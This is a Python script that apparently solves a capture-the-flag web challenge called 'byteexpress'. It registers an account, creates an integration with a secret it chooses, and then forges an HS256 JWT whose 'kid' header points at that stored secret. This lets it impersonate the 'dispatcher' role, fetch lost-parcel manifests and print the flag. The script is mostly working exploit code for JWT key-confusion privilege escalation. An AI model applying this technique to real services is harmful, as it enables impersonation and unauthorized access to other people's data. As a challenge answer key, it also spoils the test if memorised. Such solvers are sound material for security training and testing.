#!/usr/bin/env python3

import secrets
import sys
from datetime import datetime, timedelta, timezone
from urllib.parse import urljoin

import jwt
import requests

AUDIENCE = "byteexpress"


def forge_token(sub: str, key: str, kid: str) -> str:
    now = datetime.now(timezone.utc)
    payload = {
        "sub": sub,
        "aud": AUDIENCE,
        "iat": int((now - timedelta(seconds=60)).timestamp()),
        "exp": int((now + timedelta(hours=1)).timestamp()),
    }
    return jwt.encode(
        payload, key, algorithm="HS256", headers={"kid": kid, "typ": "JWT"}
    )


def main() -> int:
    base_url = (
        sys.argv[1].rstrip("/") + "/" if len(sys.argv) > 1 else "http://localhost:5000/"
    )
    session = requests.Session()
    username = "solver_" + secrets.token_hex(4)
    password = secrets.token_urlsafe(12)
    attacker_secret = "owned-" + secrets.token_hex(12)
    integration_name = "carrier_" + secrets.token_hex(3)

    try:
        session.post(
            urljoin(base_url, "register"),
            data={
                "username": username,
                "password": password,
                "password_confirmation": password,
            },
            timeout=10,
        ).raise_for_status()

        login = session.post(
            urljoin(base_url, "login"),
            data={"username": username, "password": password},
            allow_redirects=False,
            timeout=10,
        )
        if login.status_code != 302 or "token" not in session.cookies:
            print("login failed", file=sys.stderr)
            return 1

        created = session.post(
            urljoin(base_url, "api/integrations"),
            json={
                "name": integration_name,
                "webhook_url": "https://example.invalid/byteexpress",
                "secret": attacker_secret,
            },
            timeout=10,
        )
        if created.status_code != 201:
            print(
                f"integration creation failed: {created.status_code} {created.text}",
                file=sys.stderr,
            )
            return 1

        signing_reference = created.json()["signing_reference"]
        # The server resolves the JWT "kid" as a key file under its key directory;
        # the signing reference points straight at the integration secret we just
        # wrote, so it can be used verbatim as the kid.
        dispatcher_token = forge_token("dispatcher", attacker_secret, signing_reference)
        session.cookies.clear()
        session.cookies.set("token", dispatcher_token, path="/")

        parcels = session.get(
            urljoin(base_url, "api/dispatch/parcels?status=lost"), timeout=10
        )
        if parcels.status_code != 200:
            print(
                f"dispatch access failed: {parcels.status_code} {parcels.text}",
                file=sys.stderr,
            )
            return 1

        lost = parcels.json()
        if not lost or not lost[0].get("manifest"):
            print("lost parcel manifest was not returned", file=sys.stderr)
            return 1

        manifest = session.get(
            urljoin(base_url, lost[0]["manifest"].lstrip("/")), timeout=10
        )
        if manifest.status_code != 200:
            print(
                f"manifest lookup failed: {manifest.status_code} {manifest.text}",
                file=sys.stderr,
            )
            return 1

        flag = manifest.json().get("contents")
        if not flag:
            print("manifest did not include a flag", file=sys.stderr)
            return 1

        print(flag)
        return 0
    except requests.RequestException as exc:
        print(f"request failed: {exc}", file=sys.stderr)
        return 1
    except (KeyError, ValueError, jwt.PyJWTError) as exc:
        print(f"solve failed: {exc}", file=sys.stderr)
        return 1


if __name__ == "__main__":
    raise SystemExit(main())
